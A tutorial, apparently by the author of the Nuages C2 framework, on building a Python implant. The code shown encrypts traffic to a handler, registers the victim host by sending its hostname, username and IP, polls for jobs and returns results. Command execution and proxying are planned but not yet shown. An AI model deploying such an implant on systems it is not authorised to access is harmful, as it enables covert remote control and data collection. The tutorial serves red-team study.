## Introduction
It's been a year since I created Nuages and the project as come a really long way. I have been wanting to create a python Implant for linux/MacOS hosts for a while and I figured it would be a good way to demonstrate how easy it is to create a full featured implant using the Nuages API. 
The following tutorial will go through the process of building the implant using the Nuages API.

### Features
The features I want to implement are:
 - Command execution
 - File Upload
 - File Download
 - Interactive Channels
 - Socks Proxying
 - TCP fowarding

## Communicating with the API
### Setting up the environment
It take five minutes to get a Nuages Server running on a debian hosts with mongodb and node installed:

![Setup](https://user-images.githubusercontent.com/19682240/80866743-65be3480-8c5e-11ea-9cdf-c11c05f9792e.png)

### Choosing a Handler
We need our implant to go through a handler, I am going to use the simple HTTPAES256 Python handler. 

Let's start by running the handler:

![handler](https://user-images.githubusercontent.com/19682240/80867184-bafb4580-8c60-11ea-886c-74806987d03f.png)

### Talking to the Handler
The handler's protocol is fairly simple and it should be possible to reuse a lot of its code given that it is written in Python. The rough details of the communication protocol can be found [here](https://github.com/p3nt4/Nuages/tree/master/Handlers/HTTP/HTTPAES256).

This handler is accessible over HTTP post requests, we can start by writing a simple POST request using the python requests module, and then adding encryption using the AESCipher class from the Handler [code](https://github.com/p3nt4/Nuages/blob/master/Handlers/HTTP/HTTPAES256/HTTPAES256Handler.py).

```python
class NuagesConnector:
    def __init__(self, connectionString, key):
        # The URL of our handler
        self.connectionString = connectionString
        # The seed to generate our encryption key
        self.aes = AESCipher(key)

    def POST(self, url, data):
        # The Json data is sent encrypted in the request body
        encrypted_data = self.aes.encrypt(bytes(data, 'utf-8'))

        # The target URL is sent as Base64 in the Authorization header
        encrypted_url = base64.b64encode(self.aes.encrypt(bytes(url, 'utf-8')))
        headers = {'Authorization': encrypted_url}

        r = requests.post(self.connectionString, encrypted_data, headers=headers)
        if(r.status_code != 200):
            raise Exception(r.status_code)
        
        # The result must be decrypted
        return self.aes.decrypt(r.content)

nuages = NuagesConnector("http://192.168.49.133:8080","password")
response = nuages.POST("register","")
print(response)
```

Perfect! We are talking to Nuages through the Handler:

![Connected](https://user-images.githubusercontent.com/19682240/80867692-876dea80-8c63-11ea-8920-774bd2048a1b.png)

## Implementing the Nuages API
Now that we can talk to Nuages, we can get started by implementing the different API calls that the Implant must use.
We can find a brief description of the implant logic [here](https://github.com/p3nt4/Nuages/wiki/Creating-an-Implant), and the API documentation can be found [here](https://github.com/p3nt4/Nuages/wiki/Implant-API).

### Registering the Implant
The first thing the implant must do is registering. Using the **register** API call, the Implant provides some information about itself to the server and receives an ID in exchange. We can create a NuagesImplant class and a register method to obtain the id:

```python
def __init__(self, nuages, config):
        # This is the connector object the implant will use to communicate with the API
        self.nuages = nuages

        # A configuration dictionary
        self.config = config

        # The implant gathers all the information about itself when it is created
        self.os = platform.system()
        if self.os == "Windows":
            self.username = os.getenv("username")
        else:
            self.username = os.getenv("LOGNAME")
        self.hostname = socket.gethostname()
        self.ip = socket.gethostbyname(self.hostname)
        self.handler = "HTTPAES256"
        self.implantType = "Python"
        self.connectionString = self.nuages.connectionString
        self.supportedPayloads = ["cd","command"]

    def register(self):
        # The implant information is put into Json
        data = json.dumps({'os': self.os,\
             'hostname': self.hostname,\
             'localIp': self.ip,\
             'username': self.username,\
             'handler': self.handler,\
             'implantType': self.implantType,\
             'connectionString': self.connectionString,\
             'supportedPayloads': self.supportedPayloads  
                   })
        self.id = ""

        # We use the connector to obtain an id from the server
        while self.id == "":
            response = self.nuages.POST("register", data)
            self.id = json.loads(response)["_id"]
            time.sleep(5)

# Creating a connector
nuages = NuagesConnector("http://127.0.0.1:8080","password")
config = {}
# Creating the implant
implant = NuagesImplant(nuages, config)
# Registering the implant
implant.register()
```
When we run the code, we can see in the client that the implant is successfully registered:

![REGISTERED](https://user-images.githubusercontent.com/19682240/80867944-2d6e2480-8c65-11ea-89fb-60ef1e17c91d.png)

### Heartbeats
Now that our implant is registered, we can implement the main method of our implant. The start method will get it started and the heartbeat method will be called periodically. The **heartbeat **API call is used to send jobs to the Implant: the Implant sends its ID and received a list of jobs from the server.

```python
def heartbeat(self):
    # The implant send it's ID and receives a list of jobs as a response
    data = json.dumps({'id': self.id})
    response = self.nuages.POST("heartbeat", data)
    return json.loads(response)["data"]

def start(self):
    self.register()
    while True:
        jobs = self.heartbeat()
        time.sleep(int(config["sleep"]))

```

```python
nuages = NuagesConnector("http://192.168.49.133:8080","password")
config = {}
config["sleep"] = "1"
implant = NuagesImplant(nuages, config)
implant.start()
```

### Job result
The last API call we need to implement before being able to execute jobs is **jobresult**. This API call is used by the Implant to return the result of a job to the Server. If the result is too long, it can be chunked into pieces.

```python
def jobResult(self, job_id, result, error):
    # The implant wont send more than this amount of data per request
    buffersize = int(self.config["buffersize"])
    i = 0
    l = len(result)

    # If the result is empty a single request is needed
    if(l == 0):
        data = json.dumps({'moreData': False,\
            'jobId': job_id,\
            'result': "",\
            'error': error})
        self.nuages.POST("jobResult", data)
        return

    # Let's chunk the result into pieces and submit them to the server
    while(i < l):
        if(i + buffersize >= l):
            data = json.dumps({
            'moreData': False,\
            'jobId': job_id,\
            'result': result[i:],\
            'error': error})
        else:
            data = json.dumps({
            'moreData': True,\
            'jobId': job_id,\
            'result': result[i:i+buffersize],\
            'error': error})
        i += buffersize
        self.nuages.POST("jobResult", data)
    
```
Now that we have our basic API calls implemented we can start implementing our first jobs!


